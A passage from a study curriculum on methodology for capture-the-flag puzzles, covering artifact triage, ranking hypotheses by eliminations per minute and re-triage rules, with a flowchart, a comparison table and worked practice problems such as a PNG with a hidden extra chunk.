- $\text{priority} = \text{eliminations} / \text{minutes}$.
- Two dead ends on one framing → re-triage from the artifact.

**Causal edges**

- Static artifact → state and timing eliminated for free.
- Alphabet size → which encoding or language hypotheses survive.
- Ordering of experiments → search speed.
- Dead-end origin (skipped, ordered badly, non-discriminating, overran) → which row of your checklist to strengthen.

**Refuted misconceptions**

- Blank-looking ≠ esoteric language: check the alphabet first.
- A verbatim checklist ≠ a usable one: your wording carries your examples.
- Rereading ≠ refreshing: only re-derivation tests production.

**You have reached the end of the curriculum.** Take your one-page checklist into the finals.

## Chapter 6 Synthesis: Integrated Drill and Transfer

### Cross-Unit Mental Model Map

```mermaid
flowchart TD
    A["Unknown artifact"] --> B["Triage with five dimensions: representation, encoding, state, timing, semantics"]
    B --> C{"Hypothesis set empty after 90 seconds?"}
    C -->|"Yes: triage too shallow"| B
    C -->|"No"| D["Rank by eliminations / minutes"]
    S["I have seen this before = a prior on ordering only"] -.-> D
    ST["Static file: state and timing eliminated for free"] -.-> B
    AL["Alphabet size: which encodings or languages survive"] -.-> B
    D --> E["Run cheapest discriminating experiment"]
    E --> F["Predict the form of the result before confirming"]
    F --> G{"Form matches?"}
    G -->|"Yes"| H["Confirm and baseline round trip, then solve"]
    G -->|"No"| I["Re-triage from the artifact"]
    I --> B
    E --> J{"Dead end?"}
    J -->|"Null result: kills the instance, not the dimension"| D
    J -->|"Two dead ends on one framing"| I
    J --> K["Find the dead-end origin: skipped, ordered badly, non-discriminating, or overran"]
    K --> L["Strengthen that row of your personal checklist"]
    L -.-> B
```

### Side-by-Side Discrimination Table

| Situation | Hypothesis A | Hypothesis B | How to choose | Failure mode if you choose wrongly |
| --- | --- | --- | --- | --- |
| Exactly two repeating symbols, no other structure | Binary encoding | Esoteric language | Binary goes to the top of the ranking, but if the framing hints at an esoteric language, run that language's cheap structural/prefix check first. | Sinking minutes into one hypothesis because it felt familiar. |
| "Random" output across repeated trials | Crypto-key problem | State or timing channel | If the output repeats or drifts predictably, treat it as state or timing. | Attacking a key when the real signal is in the repetition or drift. |
| File says `Generated by ...` or is huge and regular | Reverse-engineer the output | Check whether the source survives inside it | Search for the source first, since it is often one `grep` away in comments. | Treating generated C as an RE target wastes the whole timebox. |
| Image is exactly 2× or ½ of a normal dimension | Noise-level hiding | Pairing (mirror, split, interleave) | Test pairing first. | Doing a slow noise analysis on a layout trick. |
| Parser count differs from raw signature count | Chase the generator or seed | The container's length fields are the artifact | The mismatch already flags the carriers, so inspect the length fields. | Chasing the random generator's seed. |
| Blank-looking file | Esoteric language | Plain whitespace or a simple encoding | Check the alphabet first. Blank-looking does not mean esoteric. | Assuming a language and skipping the cheap alphabet check. |
| Missed a drill item | Knowledge gap ("I don't know enough Morse/Python/esolangs") | Procedure miss (skipped ranking step or ignored two-dead-end rule) | Run a procedure-under-time-pressure check before concluding it is knowledge. | Studying content when the real fix is the process. |
| A test returned nothing | The dimension is dead | Only that instance is dead | A null result kills an instance, not a dimension. | Dropping a dimension that a different test would have confirmed. |
| Preparing for the finals | Reread notes or copy a checklist | Re-derive your own checklist | Only re-derivation tests production, and your own wording carries your examples. | Feeling prepared without being able to produce the procedure. |

### Interleaved Practice Set

> [!question]  
> **Problem 1.** A challenge file looks blank. A quick look at its raw bytes shows only two distinct values repeating, and the challenge description hints at an obscure programming language. You are 30 seconds in and feel sure it is binary. What do you do next, and what do you avoid?

> [!check]- Answer & Why  
> Run the cheap structural/prefix check for the hinted language *before* committing to binary. You checked the alphabet first, which is the right start, since blank-looking does not mean esoteric.
>
> Two symbols with no other structure puts binary near the top of the ranking, but the framing hint changes the order. Feeling sure is only a prior. Generate the hypothesis set, rank by eliminations per minute, and test the cheapest discriminating experiment first.

> [!question]  
> **Problem 2.** A service returns a "random" token. Over repeated requests the tokens repeat in a cycle and slowly drift. A teammate wants to start attacking the key. You have already tried two ideas under the crypto framing and both failed. What is your move?

> [!check]- Answer & Why  
> Stop the crypto framing and re-triage from the artifact. Two dead ends on one framing is the re-triage trigger.
>
> Output that repeats or drifts predictably across trials points to a **state or timing-channel hypothesis**. The cheapest experiment is to log many repeated trials and look at the pattern. Predict its form first (for example, a cycle length). If the form is wrong, re-triage again.

> [!question]  
> **Problem 3.** You get a very large, highly regular C file whose header says `Generated by ...`. You start decompiling the logic. Later you rebuild a recovered program, and it behaves differently from the original even though the code reads fine. Name two procedure mistakes and the fix for each.

> [!check]- Answer & Why
>
> - **Mistake 1:** treating generated C as an RE target. Check whether the *source* survives inside the file (for example, in comments) with a `grep` before analyzing the output.
> - **Mistake 2:** trusting a rebuilt program without a baseline. Run a baseline round trip first. Recovered code with missing `else:` lines silently changes control flow, and the baseline run exposes it.
>
> Both come from ranking by familiarity instead of by elimination per minute.

> [!question]  
> **Problem 4.** In a timed drill you miss an artifact. Your notes show you spent 8 minutes on a "this looks like Morse" idea, ran two tests that went nowhere, and never wrote a second hypothesis. You conclude, "I need to study Morse more." Also, the artifact was a static file. What does that fact eliminate, and is your conclusion justified?

> [!check]- Answer & Why  
> Not yet justified. Most misses under the clock are a skipped ranking step or an ignored two-dead-end rule, not a knowledge gap. Here you overran the ~5-minute timebox and ignored two dead ends on one framing, so the origin is procedural. Strengthen that row of your checklist.
>
> A static file eliminates state and timing for free, so the live hypotheses sit in representation, encoding and semantics. Say so and move on. An empty or single-item hypothesis set after 90 seconds also means triage was too shallow.

### Novel Transfer Challenge

> [!question]  
> You are handed `badge.png`, a static file from a challenge whose other images are all 512×512. This one is 1024×512. A PNG parser reports 4 chunks, but a raw scan for the chunk-type signature finds 5. There is no description, no `Generated by` header, and nothing matches any taught example.
>
> 1. Which of the five dimensions can you eliminate immediately, and why?
> 2. Name your two cheapest experiments, say what *form* each result should take if the hypothesis is right, and say what you do if it does not.
> 3. If your first experiment finds nothing, what has that killed and what has it not?

> [!check]- Answer & Why
>
> 1. **State and timing are eliminated.** The artifact is a static file, so these dimensions cost nothing to rule out. Say so and move on. That leaves representation, encoding and semantics.
> 2. **Experiment A, the count mismatch.** A parser count that disagrees with a raw signature count means the container's own length fields are the artifact. The predicted form is a hidden chunk at an offset the parser skipped. If you find bytes there but they are not a coherent chunk, the form is wrong, so re-triage.
>
>    **Experiment B, pairing.** A width exactly 2× normal calls for a pairing test (split, mirror or interleave) before any noise-level hiding test. The predicted form is two halves that relate to each other, such as a mirror or a split into two images. If the halves are unrelated, the form is wrong, so re-triage.
>
>    Both are cheap, so run them first and rank any slower tests (such as noise-level hiding) after them, by eliminations per minute.
> 3. A null result kills an *instance* (for example, "this particular split is not the pairing"), not the *dimension*. Try another pairing variant before abandoning pairing. If you hit two dead ends on one framing, re-triage from the artifact.
>
> "Nothing taught matches" is not a reason to be stuck. The five dimensions apply to any artifact, and the categories were never the point.

